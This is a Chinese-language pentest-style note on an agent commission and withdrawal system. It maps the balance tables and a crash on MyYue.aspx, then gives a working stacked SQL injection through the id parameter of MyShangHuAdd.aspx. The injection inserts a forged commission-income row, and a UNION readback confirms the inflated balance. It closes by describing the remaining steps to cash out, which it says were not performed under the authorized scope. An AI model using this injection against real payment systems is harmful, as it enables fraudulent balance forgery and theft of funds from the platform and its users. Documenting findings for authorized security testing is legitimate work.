# 余额模型（实测）
- UI 页：`/MyYue.aspx?MainMenuId=160`（代理商「我的余额/提现」）
- 「可提分润」`<span id="yue">` = `SUM(as_FenRun.shouru - as_FenRun.zhichu) WHERE dailishang = (as_SystemEmployee.bianhao of login user)`
- 排除项（单变量对照）：
  - `as_SystemEmployee.fenrun` varchar(20) 改为 12.34 → UI 不变
  - `as_SystemEmployeeMoney_HB` 插入 shouru=12.00/yue=12.00 → UI 仍 12.00（非 24.00），不参与
- `as_SystemEmployee.shuidian` 是「个人所得税 X 元/100 元」；为 NULL 时 MyYue.aspx.cs:45 `Convert.ToDecimal` 抛 InvalidCastException(DBNull) 导致页面 500。
- `as_SystemEmployeeMoney_HB`：Id uniqueidentifier、shouru/zhichu/yue decimal、bianhao、AddEmployeeId、type、recflg、rkno、addtime。
- `as_FenRun`：id uniqueidentifier、shouru/zhichu/jiaoyijine/shouxufei decimal、dailishang、shname、type、frtype、orderno、recflg、addtime。

# 伪造写入（堆叠）
`/MyShangHuAdd.aspx?id=00000000-0000-0000-0000-000000000000';INSERT INTO as_FenRun(...) VALUES(NEWID(),getdate(),'JG000010','TESTFLOW',12.00,0,'分润收入','报单分润','TEST20261104A','A');-- `
→ 200 正常页；UNION position3 回读 `12.00|0.00|JG000010|分润收入|报单分润|TEST20261104A`；UI yue=12.00。

# 出金链剩余卡点
MyYue 页提示「结算银行卡信息还未审核通过，无法申请提现（状态：未提交）」；页面有 huming/kahao/bankname/bankzh/lianhanghao + 「提交结算卡信息」按钮。提交卡+审核通过后才可提交提现申请（本次按授权口径未执行）。
